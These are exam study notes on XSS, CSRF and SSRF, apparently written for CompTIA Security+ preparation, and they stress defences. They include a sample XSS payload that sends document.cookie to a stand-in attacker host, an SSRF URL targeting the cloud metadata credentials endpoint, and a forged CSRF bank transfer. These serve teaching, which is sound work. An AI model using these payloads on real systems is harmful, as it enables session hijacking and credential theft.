# Video 032: Cross-Site Scripting – Stored, Reflected, DOM XSS, CSRF & SSRF

**Video Link:** [▶️ Watch Video #032 on YouTube](https://www.youtube.com/watch?v=PKgw0CLZIhE&list=PLG49S3nxzAnl4QDVqK-hOnoqcSKEIDDuv&index=32)  
**Parent Study Day:** [[00 - 20-Day Study Plan/Day 06 - Web Application Attacks (OWASP Top 10)|Day 06: Web Application Attacks (OWASP Top 10)]]  
**CompTIA Objective:** **2.3 Explain various types of vulnerabilities (Web-Based — XSS, CSRF & SSRF).**

---

## 📜 What is Cross-Site Scripting (XSS)?

**Cross-Site Scripting (XSS)** is a client-side code injection vulnerability where an attacker injects malicious **JavaScript** into a trusted web application so that the script executes inside the **victim's web browser** under the trusted site's security origin.

- **Key Difference from SQLi:** SQLi attacks the **backend database server**; XSS uses the website as a launchpad to attack **other users' browsers** (stealing session cookies, capturing keystrokes, hijacking sessions, or redirecting to phishing sites).

```
Sample Malicious XSS Payload:
<script>fetch('https://attacker.xyz/steal?c=' + document.cookie)</script>
```

---

## 🧩 The Three Types of Cross-Site Scripting (XSS)

| XSS Variant | Where Payload Lives | How Victim Gets Infected | Exam Clues |
| :--- | :--- | :--- | :--- |
| **Stored (Persistent) XSS** | **Saved permanently in the server database** (comment field, user bio, support ticket). | Every user who views the affected page automatically executes the attacker's JavaScript. | **Highest severity** — requires no phishing link; infects many victims automatically. |
| **Reflected (Non-Persistent) XSS** | Embedded inside a **crafted URL query string** or form submission; **not stored** on the server. | Victim must click a malicious link (e.g., via phishing email); the server echoes the script straight back in the HTTP response. | Look for URLs like `site.com/search?q=<script>...</script>`. |
| **DOM-Based XSS** | Executes **entirely client-side** inside the browser's Document Object Model (DOM) JavaScript. | Vulnerable client-side JS reads an untrusted source (e.g., `window.location.hash`) and writes it unsafely to `innerHTML` or `eval()`. | Payload may **never even reach the web server** (invisible to server-side WAF logs!). |

---

## 🔄 XSS vs. CSRF vs. SSRF (Critical Exam Trio)

CompTIA SY0-701 constantly tests whether you can tell these three acronyms apart in scenario questions:

```
┌──────────────────────────────────────────────────────────────────────────────┐
│  1. XSS  (Cross-Site Scripting)                                              │
│     • Exploits: TRUST A USER HAS IN A WEBSITE                                │
│     • Executes: Malicious JavaScript inside the VICTIM'S BROWSER             │
│     • Fix:      Output Encoding, Input Sanitization, CSP, HttpOnly Cookies   │
├──────────────────────────────────────────────────────────────────────────────┤
│  2. CSRF (Cross-Site Request Forgery / XSRF)                                 │
│     • Exploits: TRUST A WEBSITE HAS IN A USER'S AUTHENTICATED BROWSER        │
│     • Executes: Forged state-changing HTTP request using victim's cookies    │
│     • Fix:      Unique Anti-CSRF Tokens (Synchronizer Token) + SameSite      │
├──────────────────────────────────────────────────────────────────────────────┤
│  3. SSRF (Server-Side Request Forgery)                                       │
│     • Exploits: TRUST AN INTERNAL NETWORK HAS IN A BACKEND WEB SERVER        │
│     • Executes: Backend server fetches internal/private URLs or cloud IMDS   │
│                 (e.g., http://169.254.169.254/latest/meta-data/)             │
│     • Fix:      URL Allowlisting, Block Private/Link-Local IPs, IMDSv2       │
└──────────────────────────────────────────────────────────────────────────────┘
```

### Deep Dive on CSRF & SSRF:
- **CSRF Scenario:** You are logged into `bank.com`. In another tab, you visit `evil.com`, which contains a hidden auto-submitting form targeting `https://bank.com/transfer?to=attacker&amt=5000`. Because your browser automatically attaches your active `bank.com` session cookie, the bank thinks *you* authorized the wire!
- **SSRF Scenario:** A web app accepts a user-supplied URL to generate a PDF preview (`?url=https://...`). The attacker submits `http://169.254.169.254/latest/meta-data/iam/security-credentials/`, tricking the cloud web server into returning its own AWS IAM credentials from the internal metadata service.

---

## 🛡️ Defending Against XSS, CSRF & SSRF

1. **Context-Sensitive Output Encoding (Primary XSS Fix):** Converts dangerous characters (`<`, `>`, `"`, `'`, `&`) into harmless HTML entities (`&lt;script&gt;`) so browsers render them as literal text rather than executable code.
2. **Content Security Policy (CSP):** HTTP response header restricting which script origins the browser is permitted to execute (blocks inline `<script>` tags and unauthorized external scripts).
3. **`HttpOnly` Cookie Flag:** Prevents client-side JavaScript (`document.cookie`) from reading sensitive session cookies even if an XSS bug exists.
4. **Anti-CSRF Tokens & `SameSite` Cookies:** Every state-changing form requires a secret, unpredictable per-session token that external attacker sites cannot read; `SameSite=Strict` or `Lax` stops browsers from sending cookies on cross-site requests.
5. **SSRF Egress Allowlisting & IMDSv2:** Restrict backend URL fetchers to approved external domains, block RFC 1918 private IPs (`10.0.0.0/8`, `127.0.0.1`, `169.254.169.254`), and require session-oriented AWS **IMDSv2**.

---

## 🎯 CompTIA SY0-701 Exam Traps & Flashcard Takeaways

1. *What is the difference between Stored XSS and Reflected XSS?* **Stored XSS** persists in the server database and hits every viewer; **Reflected XSS** bounces off a single HTTP request via a crafted link.
2. *What is the primary developer defense against XSS?* Context-sensitive **Output Encoding**, strict **Input Sanitization**, and a **Content Security Policy (CSP)**.
3. *Which cookie flag blocks XSS JavaScript from stealing session cookies?* The **`HttpOnly`** cookie attribute.
4. *How do you prevent Cross-Site Request Forgery (CSRF)?* Unique **Anti-CSRF Tokens** and **`SameSite`** cookie attributes.
5. *What IP address in a web log strongly signals a cloud SSRF attack?* **`169.254.169.254`** (the cloud instance metadata endpoint).
